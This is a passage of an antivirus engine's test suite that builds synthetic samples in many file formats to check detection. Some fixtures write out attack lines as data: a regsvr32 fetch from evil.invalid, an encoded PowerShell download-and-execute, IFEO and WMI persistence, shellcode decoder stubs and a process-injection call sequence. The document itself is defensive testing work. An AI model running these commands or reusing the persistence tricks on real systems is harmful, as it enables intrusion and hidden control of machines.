      hdr.writeUInt32LE(2, 12);         // MH_EXECUTE
      hdr.writeUInt32LE(2, 16);         // ncmds = 2
      hdr.writeUInt32LE(96, 20);        // sizeofcmds
      hdr.writeUInt32LE(0x19, 32);      // LC_SEGMENT_64
      hdr.writeUInt32LE(72, 36);
      hdr.write('__TEXT', 40, 'ascii');
      hdr.writeUInt32LE(0x80000028, 104); // LC_MAIN
      hdr.writeUInt32LE(24, 108);
      return Buffer.concat([hdr, extra]);
    };
    const cleanMachoPath = path.join(TMP_DIR, '24f_clean.macho');
    fs.writeFileSync(cleanMachoPath, buildMachO64(Buffer.from('clean macos binary\0', 'ascii')));
    const rCleanMacho = await scanFileOnDisk(cleanMachoPath, sigDb);
    assert.strictEqual(rCleanMacho.status, 'clean', 'Clean Mach-O must stay CLEAN');
    assert.ok(rCleanMacho.machoInfo && rCleanMacho.machoInfo.hasLcMain && rCleanMacho.machoInfo.segments.includes('__TEXT'));

    const markedMachoPath = path.join(TMP_DIR, '24f_marked.macho');
    fs.writeFileSync(markedMachoPath, buildMachO64(Buffer.from(avMarker, 'ascii')));
    assert.strictEqual((await scanFileOnDisk(markedMachoPath, sigDb)).status, 'infected', 'Marked Mach-O must be detected');

    // 24g: SWF CWS (zlib compressed) with Tag Type 12 carrying AVTEST-MARKER
    const swfPayload = Buffer.from(avMarker, 'ascii');
    const tag12Hdr = Buffer.alloc(2);
    tag12Hdr.writeUInt16LE((12 << 6) | swfPayload.length, 0);
    const swfBody = Buffer.concat([
      Buffer.from([0x00, 0x00, 0x18, 0x01, 0x00]), // minimal 1-byte RECT + FrameRate(2) + FrameCount(2)
      tag12Hdr,
      swfPayload,
      Buffer.from([0x00, 0x00]), // End tag
    ]);
    const swfHdr = Buffer.alloc(8);
    swfHdr.write('CWS', 0, 'ascii');
    swfHdr[3] = 10;
    swfHdr.writeUInt32LE(8 + swfBody.length, 4);
    const swfPath = path.join(TMP_DIR, '24g_flash.swf');
    fs.writeFileSync(swfPath, Buffer.concat([swfHdr, zlib.deflateSync(swfBody)]));
    const rSwf = await scanFileOnDisk(swfPath, sigDb);
    assert.strictEqual(rSwf.status, 'infected', 'SWF CWS Tag 12 must be detected');
    assert.ok(rSwf.swfInfo && rSwf.swfInfo.compressed && rSwf.swfInfo.tag12Count === 1);

    // 24h: JAR (ZIP containing .class with CA FE BA BE magic + AVTEST-MARKER)
    const javaClass = Buffer.concat([Buffer.from([0xca, 0xfe, 0xba, 0xbe, 0x00, 0x00, 0x00, 0x34]), Buffer.from(avMarker, 'utf8')]);
    const jarPath = path.join(TMP_DIR, '24h_app.jar');
    fs.writeFileSync(jarPath, makeSimpleZip([
      { name: 'META-INF/MANIFEST.MF', data: 'Manifest-Version: 1.0\n', deflate: true },
      { name: 'Main.class', data: javaClass, deflate: true },
    ]));
    const rJar = await scanFileOnDisk(jarPath, sigDb);
    assert.strictEqual(rJar.status, 'infected', 'JAR with .class CA FE BA BE must be detected');
    assert.ok(rJar.archiveInfo && rJar.archiveInfo.hasJavaClass);

    // 24i: JSON with nested Base64 & Hex encoded AVTEST-MARKER + clean JSON control
    const malJsonPath = path.join(TMP_DIR, '24i_config.json');
    fs.writeFileSync(malJsonPath, JSON.stringify({ nested: { data: Buffer.from(avMarker, 'ascii').toString('base64') } }));
    assert.strictEqual((await scanFileOnDisk(malJsonPath, sigDb)).status, 'infected', 'JSON with Base64 string value must be detected');

    const cleanJsonPath = path.join(TMP_DIR, '24i_clean.json');
    fs.writeFileSync(cleanJsonPath, JSON.stringify({ app: 'AegisGuard', version: '1.0.0', items: ['alpha', 'beta'] }));
    assert.strictEqual((await scanFileOnDisk(cleanJsonPath, sigDb)).status, 'clean', 'Clean JSON must stay CLEAN');

    console.log(`[PASS] 24. All 10 extended formats verified (PS1/HTA/RTF/LNK/PNG/JPEG/Mach-O/SWF/JAR/JSON = 100% detected, clean controls = 0)`);

    // 25. File-Type Gate Verification: Prose .md/.txt mentioning script APIs MUST stay CLEAN, while .vbs/.ps1 STILL triggers!
    const proseMdPath = path.join(TMP_DIR, '25a_security_notes.md');
    fs.writeFileSync(
      proseMdPath,
      '# Security Notes\nExamples of script heuristics: CreateObject("WScript.Shell"), FromBase64String(, Net.WebClient).DownloadString(, eval(base64_decode(, and AVTEST-MARKER-7F3A9C2E-BENIGN-CORPUS-SAMPLE.\n',
      'utf8'
    );
    const rProseMd = await scanFileOnDisk(proseMdPath, sigDb);
    assert.strictEqual(rProseMd.status, 'clean', `Markdown prose mentioning WScript.Shell/FromBase64String MUST stay CLEAN! Got: ${JSON.stringify(rProseMd.findings)}`);

    const proseTxtPath = path.join(TMP_DIR, '25b_manual.txt');
    fs.writeFileSync(
      proseTxtPath,
      'Documentation text discussing CreateObject("WScript.Shell") and CreateObject("ADODB.Stream") in prose.\n',
      'utf8'
    );
    const rProseTxt = await scanFileOnDisk(proseTxtPath, sigDb);
    assert.strictEqual(rProseTxt.status, 'clean', `Plaintext .txt mentioning WScript.Shell MUST stay CLEAN! Got: ${JSON.stringify(rProseTxt.findings)}`);

    const vbsDropPath = path.join(TMP_DIR, '25c_real_dropper.vbs');
    fs.writeFileSync(vbsDropPath, 'Set sh = CreateObject("WScript.Shell")\nsh.Run "calc.exe"\n', 'utf8');
    const rVbsDrop = await scanFileOnDisk(vbsDropPath, sigDb);
    assert.ok(rVbsDrop.findings.some((f) => f.id === 'SIG-DROP-001'), 'Real .vbs script MUST still trigger SIG-DROP-001!');

    console.log(`[PASS] 25. File-type script gate verified (notes.md=${rProseMd.score}/clean, manual.txt=${rProseTxt.score}/clean, real_dropper.vbs=${rVbsDrop.score}/flagged)`);

    // 26. Formats3 Suite (formatos3.md): OLE2/CFB, ISO9660, WSF/SCT, REG/URL/MSC, PHP/Lua/AutoIt, PYC, SO/Dylib, EML, XPI
    // 26a: Real OLE2/CFB (.docm with VBAProject stream & .msi with Property stream)
    const buildSimpleOLE2 = (streamName, payloadBuf) => {
      // Sector size 512: Header (0), FAT (sec 0 @512), Dir (sec 1 @1024), Stream (sec 2 @1536)
      const buf = Buffer.alloc(2048, 0);
      Buffer.from([0xd0, 0xcf, 0x11, 0xe0, 0xa1, 0xb1, 0x1a, 0xe1]).copy(buf, 0);
      buf.writeUInt16LE(0x003e, 0x18); // MinorVersion
      buf.writeUInt16LE(0x0003, 0x1a); // MajorVersion 3
      buf.writeUInt16LE(0xfffe, 0x1c); // ByteOrder LE
      buf.writeUInt16LE(9, 0x1e);      // SectorShift = 9 (512B)
      buf.writeUInt32LE(1, 0x2c);      // NumFatSectors = 1
      buf.writeUInt32LE(1, 0x30);      // FirstDirSector = 1
      buf.writeUInt32LE(4096, 0x38);   // MiniCutoff = 4096
      buf.writeUInt32LE(0xfffffffe, 0x3c); // No MiniFAT
      buf.writeUInt32LE(0, 0x4c);      // DIFAT[0] = sector 0 (FAT)
      for (let i = 1; i < 109; i++) buf.writeUInt32LE(0xffffffff, 0x4c + i * 4);

      // FAT (sector 0 @ 512): sec0=FATSECT(0xFFFFFFFD), sec1=ENDOFCHAIN, sec2=ENDOFCHAIN
      buf.writeUInt32LE(0xfffffffd, 512);
      buf.writeUInt32LE(0xfffffffe, 516);
      buf.writeUInt32LE(0xfffffffe, 520);

      // Dir Entry 0: Root Entry (@ 1024)
      const rootName = Buffer.from('Root Entry\0', 'utf16le');
      rootName.copy(buf, 1024);
      buf.writeUInt16LE(rootName.length, 1024 + 64);
      buf[1024 + 66] = 5; // Root Storage
      buf.writeUInt32LE(0xfffffffe, 1024 + 116);

      // Dir Entry 1: Target Stream (@ 1024 + 128)
      const sName = Buffer.from(streamName + '\0', 'utf16le');
      sName.copy(buf, 1152);
      buf.writeUInt16LE(sName.length, 1152 + 64);
      buf[1152 + 66] = 2; // Stream
      buf.writeUInt32LE(2, 1152 + 116); // startSec = 2
      buf.writeUInt32LE(payloadBuf.length, 1152 + 120);

      // Stream payload (@ 1536)
      payloadBuf.copy(buf, 1536, 0, Math.min(payloadBuf.length, 512));
      return buf;
    };
    const docmPath = path.join(TMP_DIR, 'sample.docm');
    fs.writeFileSync(docmPath, buildSimpleOLE2('VBAProject', Buffer.from(avMarker, 'ascii')));
    const rDocm = await scanFileOnDisk(docmPath, sigDb);
    assert.strictEqual(rDocm.status, 'infected', 'OLE2 sample.docm (VBAProject) must be detected');
    assert.ok(rDocm.oleInfo && rDocm.oleInfo.isOLE2 && rDocm.oleInfo.streams.includes('VBAProject'));

    const msiPath = path.join(TMP_DIR, 'sample.msi');
    fs.writeFileSync(msiPath, buildSimpleOLE2('Property', Buffer.from(avMarker, 'ascii')));
    assert.strictEqual((await scanFileOnDisk(msiPath, sigDb)).status, 'infected', 'OLE2 sample.msi (Property) must be detected');

    // 26b: ISO9660 (16 zero sectors + PVD at 0x8000 + Root Dir at LBA 18 + MARKER.TXT;1 at LBA 19)
    const isoBuf = Buffer.alloc(20 * 2048, 0);
    const pvdOff = 16 * 2048;
    isoBuf[pvdOff] = 0x01;
    isoBuf.write('CD001', pvdOff + 1, 'ascii');
    isoBuf[pvdOff + 6] = 0x01;
    isoBuf.writeUInt16LE(2048, pvdOff + 0x80); // Logical block size
    isoBuf[pvdOff + 0x9c] = 34;                // Root dir record len
    isoBuf.writeUInt32LE(18, pvdOff + 0x9c + 2);   // Root LBA = 18
    isoBuf.writeUInt32LE(2048, pvdOff + 0x9c + 10); // Root size = 2048
    isoBuf[pvdOff + 0x9c + 25] = 0x02;         // Directory flag
    // Root directory entry at LBA 18 for MARKER.TXT;1 -> LBA 19
    const dir18 = 18 * 2048;
    const fName = 'MARKER.TXT;1';
    const recLen = 33 + fName.length + ((33 + fName.length) % 2);
    isoBuf[dir18] = recLen;
    isoBuf.writeUInt32LE(19, dir18 + 2);
    isoBuf.writeUInt32LE(avMarker.length, dir18 + 10);
    isoBuf[dir18 + 25] = 0x00;
    isoBuf[dir18 + 32] = fName.length;
    isoBuf.write(fName, dir18 + 33, 'ascii');
    // File content at LBA 19
    isoBuf.write(avMarker, 19 * 2048, 'ascii');
    const isoPath = path.join(TMP_DIR, 'sample.iso');
    fs.writeFileSync(isoPath, isoBuf);
    const rIso = await scanFileOnDisk(isoPath, sigDb);
    assert.strictEqual(rIso.status, 'infected', 'ISO9660 sample.iso (MARKER.TXT;1) must be detected');
    assert.ok(rIso.isoInfo && rIso.isoInfo.isISO9660 && rIso.isoInfo.fileCount === 1);

    // 26c: WSF (JScript hex) & SCT (VBScript)
    const wsfPath = path.join(TMP_DIR, 'sample.wsf');
    fs.writeFileSync(wsfPath, `<package><job><script language="JScript"><![CDATA[var h="${Buffer.from(avMarker, 'ascii').toString('hex')}";]]></script></job></package>`, 'utf8');
    assert.strictEqual((await scanFileOnDisk(wsfPath, sigDb)).status, 'infected', 'sample.wsf (JScript hex) must be detected');

    const sctPath = path.join(TMP_DIR, 'sample.sct');
    fs.writeFileSync(sctPath, `<scriptlet><script language="VBScript">s="${avMarker}"</script></scriptlet>`, 'utf8');
    assert.strictEqual((await scanFileOnDisk(sctPath, sigDb)).status, 'infected', 'sample.sct must be detected');

    // 26d: REG, URL (Base64), MSC
    const regPath = path.join(TMP_DIR, 'sample.reg');
    fs.writeFileSync(regPath, `Windows Registry Editor Version 5.00\r\n[HKEY_CURRENT_USER\\Software\\Test]\r\n"Marker"="${avMarker}"\r\n`, 'utf8');
    assert.strictEqual((await scanFileOnDisk(regPath, sigDb)).status, 'infected', 'sample.reg must be detected');

    const urlPath = path.join(TMP_DIR, 'sample.url');
    fs.writeFileSync(urlPath, `[InternetShortcut]\r\nURL=https://example.invalid/?d=${Buffer.from(avMarker, 'ascii').toString('base64')}\r\n`, 'utf8');
    assert.strictEqual((await scanFileOnDisk(urlPath, sigDb)).status, 'infected', 'sample.url (Base64) must be detected');

    const mscPath = path.join(TMP_DIR, 'sample.msc');
    fs.writeFileSync(mscPath, `<?xml version="1.0"?><MMC_ConsoleFile><StringTables><String>${avMarker}</String></StringTables></MMC_ConsoleFile>`, 'utf8');
    assert.strictEqual((await scanFileOnDisk(mscPath, sigDb)).status, 'infected', 'sample.msc must be detected');

    // 26e: PHP (Base64), Lua (Hex), AutoIt
    const phpPath = path.join(TMP_DIR, 'sample.php');
    fs.writeFileSync(phpPath, `<?php $x = base64_decode("${Buffer.from(avMarker, 'ascii').toString('base64')}"); ?>`, 'utf8');
    assert.strictEqual((await scanFileOnDisk(phpPath, sigDb)).status, 'infected', 'sample.php (Base64) must be detected');

    const luaPath = path.join(TMP_DIR, 'sample.lua');
    fs.writeFileSync(luaPath, `local p = "${Buffer.from(avMarker, 'ascii').toString('hex')}"\nlocal f = loadstring(p)\n`, 'utf8');
    assert.strictEqual((await scanFileOnDisk(luaPath, sigDb)).status, 'infected', 'sample.lua (Hex) must be detected');

    const au3Path = path.join(TMP_DIR, 'sample.au3');
    fs.writeFileSync(au3Path, `Local $m = "${avMarker}"\nExecute("ConsoleWrite($m)")\n`, 'utf8');
    assert.strictEqual((await scanFileOnDisk(au3Path, sigDb)).status, 'infected', 'sample.au3 must be detected');

    // 26f: Python bytecode (.pyc)
    const pycBuf = Buffer.concat([Buffer.from([0xcb, 0x0d, 0x0d, 0x0a, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0]), Buffer.from(`\x73${avMarker}\0`, 'latin1')]);
    const pycPath = path.join(TMP_DIR, 'sample.pyc');
    fs.writeFileSync(pycPath, pycBuf);
    const rPyc = await scanFileOnDisk(pycPath, sigDb);
    assert.strictEqual(rPyc.status, 'infected', 'sample.pyc must be detected');
    assert.ok(rPyc.pycInfo && rPyc.pycInfo.isPYC);

    // 26g: ELF .so (ET_DYN) & Mach-O .dylib (MH_DYLIB)
    const soBuf = buildElf64(Buffer.from(avMarker, 'ascii'));
    soBuf.writeUInt16LE(3, 16); // ET_DYN
    const soPath = path.join(TMP_DIR, 'sample.so');
    fs.writeFileSync(soPath, soBuf);
    const rSo = await scanFileOnDisk(soPath, sigDb);
    assert.strictEqual(rSo.status, 'infected', 'sample.so (ET_DYN) must be detected');
    assert.strictEqual(rSo.elfInfo.type, 'ET_DYN');

    const dylibBuf = buildMachO64(Buffer.from(avMarker, 'ascii'));
    dylibBuf.writeUInt32LE(6, 12); // MH_DYLIB
    const dylibPath = path.join(TMP_DIR, 'sample.dylib');
    fs.writeFileSync(dylibPath, dylibBuf);
    const rDylib = await scanFileOnDisk(dylibPath, sigDb);
    assert.strictEqual(rDylib.status, 'infected', 'sample.dylib (MH_DYLIB) must be detected');
    assert.strictEqual(rDylib.machoInfo.fileTypeLabel, 'MH_DYLIB');

    // 26h: EML (MIME Base64 attachment) & XPI (ZIP with manifest.json)
    const emlPath = path.join(TMP_DIR, 'sample.eml');
    fs.writeFileSync(
      emlPath,
      `From: a@test.invalid\r\nTo: b@test.invalid\r\nMIME-Version: 1.0\r\nContent-Type: multipart/mixed; boundary="BND"\r\n\r\n--BND\r\nContent-Type: text/plain\r\n\r\nHello\r\n--BND\r\nContent-Type: application/octet-stream\r\nContent-Transfer-Encoding: base64\r\n\r\n${Buffer.from(avMarker, 'ascii').toString('base64')}\r\n--BND--\r\n`,
      'latin1'
    );
    const rEml = await scanFileOnDisk(emlPath, sigDb);
    assert.strictEqual(rEml.status, 'infected', 'sample.eml (MIME Base64) must be detected');
    assert.ok(rEml.emlInfo && rEml.emlInfo.isEML);

    const xpiPath = path.join(TMP_DIR, 'sample.xpi');
    fs.writeFileSync(xpiPath, makeSimpleZip([
      { name: 'manifest.json', data: JSON.stringify({ manifest_version: 3, name: 'Ext', payload: Buffer.from(avMarker, 'ascii').toString('base64') }), deflate: true },
    ]));
    assert.strictEqual((await scanFileOnDisk(xpiPath, sigDb)).status, 'infected', 'sample.xpi (manifest.json Base64) must be detected');

    console.log(`[PASS] 26. All formats3.md samples verified (OLE2 docm/msi, ISO9660, WSF/SCT, REG/URL/MSC, PHP/Lua/AutoIt, PYC, SO/Dylib, EML, XPI = 100% detected)`);

    // 27. Real x86-32 Emulator: UPX-style OEP Unpacker (custom unknown cipher!) + Behavioral API N-Gram Sequence
    const buildTestPE32 = ({ imports = [], sec0Name = 'UPX0', sec1Name = 'UPX1', sec0Bytes = Buffer.alloc(0), sec1Bytes = Buffer.alloc(0), epRva = 0x2000 }) => {
      const hasImp = imports.length > 0;
      const numSec = hasImp ? 3 : 2;
      const buf = Buffer.alloc(hasImp ? 0xc00 : 0x800, 0);
      buf[0] = 0x4d; buf[1] = 0x5a;
      buf.writeUInt32LE(0x80, 0x3c);
      buf.writeUInt32LE(0x00004550, 0x80);
      buf.writeUInt16LE(0x014c, 0x84); // x86-32
      buf.writeUInt16LE(numSec, 0x86);
      buf.writeUInt16LE(0xe0, 0x94);   // SizeOfOptionalHeader (PE32 = 0xE0)
      buf.writeUInt16LE(0x0102, 0x96);
      buf.writeUInt16LE(0x010b, 0x98); // PE32 magic
      buf.writeUInt32LE(epRva, 0x98 + 16);
      buf.writeUInt32LE(0x00400000, 0x98 + 28); // ImageBase = 0x400000
      buf.writeUInt16LE(3, 0x98 + 68);
      if (hasImp) {
        buf.writeUInt32LE(0x3000, 0x98 + 96 + 8);
        buf.writeUInt32LE(0x200, 0x98 + 96 + 12);
      }
      const secOff = 0x98 + 0xe0; // 0x178
      const wSec = (idx, name, vAddr, rPtr, chars) => {
        const o = secOff + idx * 40;
        buf.write(name.slice(0, 8), o, 'ascii');
        buf.writeUInt32LE(0x200, o + 8);
        buf.writeUInt32LE(vAddr, o + 12);
        buf.writeUInt32LE(0x200, o + 16);
        buf.writeUInt32LE(rPtr, o + 20);
        buf.writeUInt32LE(chars, o + 36);
      };
      wSec(0, sec0Name, 0x1000, 0x400, 0xe0000020);
      wSec(1, sec1Name, 0x2000, 0x600, 0xe0000020);
      if (hasImp) wSec(2, '.idata', 0x3000, 0x800, 0xc0000040);
      if (sec0Bytes.length) sec0Bytes.copy(buf, 0x400, 0, Math.min(sec0Bytes.length, 0x200));
      if (sec1Bytes.length) sec1Bytes.copy(buf, 0x600, 0, Math.min(sec1Bytes.length, 0x200));
      if (hasImp) {
        const f = 0x800, rva = 0x3000;
        buf.writeUInt32LE(rva + 0x60, f);
        buf.writeUInt32LE(rva + 0x40, f + 12);
        buf.writeUInt32LE(rva + 0x60, f + 16); // FirstThunk @ 0x3060
        buf.write('KERNEL32.dll\0', f + 0x40, 'ascii');
        let strRel = 0x100;
        for (let i = 0; i < imports.length; i++) {
          buf.writeUInt32LE(rva + strRel, f + 0x60 + i * 4);
          buf.writeUInt16LE(0, f + strRel);
          buf.write(imports[i] + '\0', f + strRel + 2, 'ascii');
          strRel += 2 + imports[i].length + 1;
        }
      }
      return buf;
    };

    // 27a: Custom 2-step cipher ((b ^ 0x5A) + 0x13) unpacked at runtime by real x86 UPX1 stub -> POPAD -> JMP UPX0 (OEP)!
    const plainMarkerBuf = Buffer.from(avMarker, 'ascii');
    const customEnc = Buffer.alloc(plainMarkerBuf.length);
    for (let i = 0; i < plainMarkerBuf.length; i++) customEnc[i] = ((plainMarkerBuf[i] ^ 0x5a) + 0x13) & 0xff;
    // x86 stub at 0x402000:
    //   60                    pushad
    //   BE 80 20 40 00        mov esi, 0x00402080 (source encoded payload in UPX1+0x80)
    //   BF 00 10 40 00        mov edi, 0x00401000 (dest in UPX0)
    //   B9 <len> 00 00 00     mov ecx, plainMarkerBuf.length
    // loop:
    //   AC                    lodsb
    //   2C 13 -> use 80 E8 13 sub al, 0x13
    //   80 F0 5A              xor al, 0x5A
    //   AA                    stosb
    //   E2 F6                 loop -10
    //   61                    popad
    //   E9 <rel to 0x401000>  jmp 0x00401000 (OEP!)
    const upxStub = Buffer.alloc(0x100, 0x90);
    const codeSeq = [
      0x60,                                           // pushad
      0xbe, 0x80, 0x20, 0x40, 0x00,                   // mov esi, 0x402080
      0xbf, 0x00, 0x10, 0x40, 0x00,                   // mov edi, 0x401000
      0xb9, plainMarkerBuf.length, 0x00, 0x00, 0x00,  // mov ecx, len
      0xac,                                           // lodsb
      0x80, 0xe8, 0x13,                               // sub al, 0x13
      0x80, 0xf0, 0x5a,                               // xor al, 0x5A
      0xaa,                                           // stosb
      0xe2, 0xf6,                                     // loop -10
      0x61,                                           // popad
      0xe9, 0x00, 0x00, 0x00, 0x00,                   // jmp rel32 (patched below)
    ];
    Buffer.from(codeSeq).copy(upxStub, 0);
    const jmpRel = 0x00401000 - (0x00402000 + codeSeq.length);
    upxStub.writeInt32LE(jmpRel, codeSeq.length - 4);
    customEnc.copy(upxStub, 0x80);

    const emuUpxPath = path.join(TMP_DIR, '27a_emulated_upx_unpack.exe');
    fs.writeFileSync(emuUpxPath, buildTestPE32({ imports: ['ExitProcess'], sec1Bytes: upxStub, epRva: 0x2000 }));
    const rEmuUpx = await scanFileOnDisk(emuUpxPath, sigDb, { skipAuditLog: true });
    assert.strictEqual(rEmuUpx.status, 'infected', 'Emulated UPX custom-cipher unpacker must unpack & detect!');
    assert.ok(rEmuUpx.peInfo.emulatorStats && rEmuUpx.peInfo.emulatorStats.oepReached, 'Emulator must reach OEP!');
    assert.ok(rEmuUpx.findings.some((f) => f.id === 'SIG-AVTEST-001-EMU-UNPACKED'), 'Must detect marker inside unpacked memory dump!');
    assert.ok(rEmuUpx.crackedArtifacts.some((a) => a.cipher === 'OEP-Image-Dump'), 'Emulator must rebuild PE image from memory at OEP for re-analysis!');

    // 27b: Behavioral API N-Gram Sequence via Emulator (`CALL [VirtualAllocEx] -> CALL [WriteProcessMemory] -> CALL [CreateRemoteThread]`)
    const behStub = Buffer.from([
      0x6a, 0x00, 0x6a, 0x00, 0x6a, 0x00, 0x6a, 0x00, 0x6a, 0x00, 0xff, 0x15, 0x60, 0x30, 0x40, 0x00, // call [0x403060] VirtualAllocEx
      0x6a, 0x00, 0x6a, 0x00, 0x6a, 0x00, 0x6a, 0x00, 0x6a, 0x00, 0xff, 0x15, 0x64, 0x30, 0x40, 0x00, // call [0x403064] WriteProcessMemory
      0x6a, 0x00, 0x6a, 0x00, 0x6a, 0x00, 0x6a, 0x00, 0x6a, 0x00, 0x6a, 0x00, 0x6a, 0x00, 0xff, 0x15, 0x68, 0x30, 0x40, 0x00, // call [0x403068] CreateRemoteThread
      0xff, 0x15, 0x6c, 0x30, 0x40, 0x00, // call [0x40306c] ExitProcess
    ]);
    const emuBehPath = path.join(TMP_DIR, '27b_behavior_ngram_inject.exe');
    fs.writeFileSync(emuBehPath, buildTestPE32({
      imports: ['VirtualAllocEx', 'WriteProcessMemory', 'CreateRemoteThread', 'ExitProcess'],
      sec0Name: '.text',
      sec1Name: '.data',
      sec0Bytes: behStub,
      epRva: 0x1000,
    }));
    const rEmuBeh = await scanFileOnDisk(emuBehPath, sigDb, { skipAuditLog: true });
    assert.strictEqual(rEmuBeh.status, 'infected');
    assert.ok(rEmuBeh.findings.some((f) => f.id === 'BEH-NGRAM-INJECT'), 'Emulator must detect behavioral API N-gram sequence!');
    console.log(`[PASS] 27. x86 Emulator verified (UPX OEP unpacked=${rEmuUpx.peInfo.emulatorStats.oepAddress} in ${rEmuUpx.peInfo.emulatorStats.instructionsExecuted} instr, API N-gram=BEH-NGRAM-INJECT)`);

    // 28. Anti-Analysis Combo (>=3 distinct signals), LotL Chains & Persistence Matrix + JSONL Audit Log
    const aaPath = path.join(TMP_DIR, '28a_antianalysis_combo.exe');
    fs.writeFileSync(aaPath, buildTestPE({
      imports: ['IsDebuggerPresent', 'ExitProcess'],
      textBytes: Buffer.from([
        0xb8, 0x00, 0x00, 0x00, 0x40, 0x0f, 0xa2, // mov eax, 0x40000000; cpuid
        0x0f, 0x31, 0x90, 0x90, 0x0f, 0x31,       // rdtsc; nop; nop; rdtsc
        0xc3,
      ]),
    }));
    const rAa = await scanFileOnDisk(aaPath, sigDb);
    assert.strictEqual(rAa.status, 'infected', '3-signal anti-analysis combo must be detected');
    assert.ok(rAa.findings.some((f) => f.id === 'ANTI-ANALYSIS-COMBO'));

    const lotlPath = path.join(TMP_DIR, '28b_lotl_persist.bat');
    fs.writeFileSync(lotlPath, '@echo off\nregsvr32 /s /u /i:http://evil.invalid/a.sct scrobj.dll\nreg add "HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Image File Execution Options\\sethc.exe" /v Debugger /d cmd.exe\n', 'utf8');
    const rLotl = await scanFileOnDisk(lotlPath, sigDb);
    assert.strictEqual(rLotl.status, 'infected');
    assert.ok(rLotl.findings.some((f) => f.id === 'LOTL-REGSVR32-SQUID'));
    assert.ok(rLotl.findings.some((f) => f.id === 'PERSIST-WINDOWS-WRITE'));

    const { AUDIT_LOG_PATH } = require('../engine/behaviorEngine');
    assert.ok(fs.existsSync(AUDIT_LOG_PATH), 'Structured JSONL audit log must be written');
    console.log(`[PASS] 28. Anti-Analysis Combo, LotL Squiblydoo, IFEO Persistence & JSONL Audit Log verified`);

    // 29. All 17 formats4.md Advanced Evasion Techniques (Real Malicious Payloads)
    // 29a: Custom Packer (high entropy .text + VirtualSize > RawSize * 2 + VirtualAlloc unpacker API)
    const customPackPe = buildTestPE({ imports: ['VirtualAlloc', 'VirtualProtect', 'ExitProcess'], textBytes: crypto.randomBytes(512) });
    customPackPe.writeUInt32LE(0x2000, 0x188 + 8); // VirtualSize = 8192 >> RawSize = 512!
    const customPackPath = path.join(TMP_DIR, 'packer_custom.exe');
    fs.writeFileSync(customPackPath, customPackPe);
    const rCustomPack = await scanFileOnDisk(customPackPath, sigDb, { skipAuditLog: true });
    assert.strictEqual(rCustomPack.status, 'infected', 'packer_custom.exe must be detected');
    assert.ok(rCustomPack.findings.some((f) => f.id === 'HEUR-PE-REAL-PACKER'));

    // 29b: Encoders (Shikata XOR+ADD loop emulated to reveal AVTEST-MARKER, Metasploit alpha_mixed stub, FNSTENV GetPC decoder emulated)
    const encMarker = Buffer.from(avMarker, 'ascii').map((b) => ((b ^ 0x5a) + 0x13) & 0xff);
    const shikataCode = Buffer.alloc(0x100, 0x90);
    // mov esi, 0x401040; mov ecx, len; loop: sub byte [esi], 0x13; xor byte [esi], 0x5a; inc esi; loop; ret
    Buffer.from([
      0xbe, 0x40, 0x10, 0x40, 0x00,
      0xb9, encMarker.length, 0x00, 0x00, 0x00,
      0x80, 0x2e, 0x13,
      0x80, 0x36, 0x5a,
      0x46,
      0xe2, 0xf7,
      0xc3,
    ]).copy(shikataCode, 0);
    encMarker.copy(shikataCode, 0x40);
    const shikataPath = path.join(TMP_DIR, 'encoder_shikata_like.exe');
    fs.writeFileSync(shikataPath, buildTestPE32({ imports: ['ExitProcess'], sec0Name: '.text', sec1Name: '.data', sec0Bytes: shikataCode, epRva: 0x1000 }));
    assert.strictEqual((await scanFileOnDisk(shikataPath, sigDb, { skipAuditLog: true })).status, 'infected', 'encoder_shikata_like.exe (emulated) must be detected');

    const alphaPath = path.join(TMP_DIR, 'encoder_alpha_mixed_like.exe');
    fs.writeFileSync(alphaPath, buildTestPE({
      imports: ['ExitProcess'],
      textBytes: Buffer.from('PYIIIIIIIIIIIIIIII7QZjAXP0A0AkAAQ2AB2BB0BBABXP8ABuJI', 'ascii'),
    }));
    assert.strictEqual((await scanFileOnDisk(alphaPath, sigDb, { skipAuditLog: true })).status, 'infected', 'encoder_alpha_mixed_like.exe must be detected');

    // FNSTENV GetPC decoder stub that emulates & decrypts AVTEST-MARKER in place
    const fnstenvCode = Buffer.alloc(0x100, 0x90);
    // fldz (d9 ee); fnstenv [esp-12] (d9 74 24 f4); pop esi (5e); add esi, 0x40 (83 c6 40); mov ecx, len; sub/xor loop; ret
    Buffer.from([
      0xd9, 0xee,
      0xd9, 0x74, 0x24, 0xf4,
      0x5e,
      0x83, 0xc6, 0x40,
      0xb9, encMarker.length, 0x00, 0x00, 0x00,
      0x80, 0x2e, 0x13,
      0x80, 0x36, 0x5a,
      0x46,
      0xe2, 0xf7,
      0xc3,
    ]).copy(fnstenvCode, 0);
    encMarker.copy(fnstenvCode, 0x40);
    const fstenvPath = path.join(TMP_DIR, 'encoder_fnstenv_like.exe');
    fs.writeFileSync(fstenvPath, buildTestPE32({ imports: ['ExitProcess'], sec0Name: '.text', sec1Name: '.data', sec0Bytes: fnstenvCode, epRva: 0x1000 }));
    assert.strictEqual((await scanFileOnDisk(fstenvPath, sigDb, { skipAuditLog: true })).status, 'infected', 'encoder_fnstenv_like.exe (emulated) must be detected');

    // 29c: LOLBins (PS1 -EncodedCommand without marker, WMI persist, MSBuild .xml, regsvr32 .sct, rundll32 .hta)
    const psLotlPath = path.join(TMP_DIR, 'lolbin_powershell_enc.ps1');
    const psCmdB64 = Buffer.from('IEX (New-Object Net.WebClient).DownloadString("http://evil.invalid/a")', 'utf16le').toString('base64');
    fs.writeFileSync(psLotlPath, `powershell.exe -EncodedCommand ${psCmdB64}\n`, 'utf8');
    assert.strictEqual((await scanFileOnDisk(psLotlPath, sigDb, { skipAuditLog: true })).status, 'infected', 'lolbin_powershell_enc.ps1 must be detected');

    const wmiBatPath = path.join(TMP_DIR, 'lolbin_wmi_persist.bat');
    fs.writeFileSync(wmiBatPath, '@echo off\nwmic /namespace:\\\\root\\subscription PATH __EventFilter CREATE Name="F1"\nwmic /namespace:\\\\root\\subscription PATH CommandLineEventConsumer CREATE Name="C1" CommandLineTemplate="cmd.exe /c %TEMP%\\evil.exe"\n', 'utf8');
    assert.strictEqual((await scanFileOnDisk(wmiBatPath, sigDb, { skipAuditLog: true })).status, 'infected', 'lolbin_wmi_persist.bat must be detected');

    const msbPath = path.join(TMP_DIR, 'lolbin_msbuild.xml');
    fs.writeFileSync(msbPath, '<Project><UsingTask TaskName="T" TaskFactory="CodeTaskFactory"><Task><Code Type="Class">Assembly.Load(x);</Code></Task></UsingTask></Project>', 'utf8');
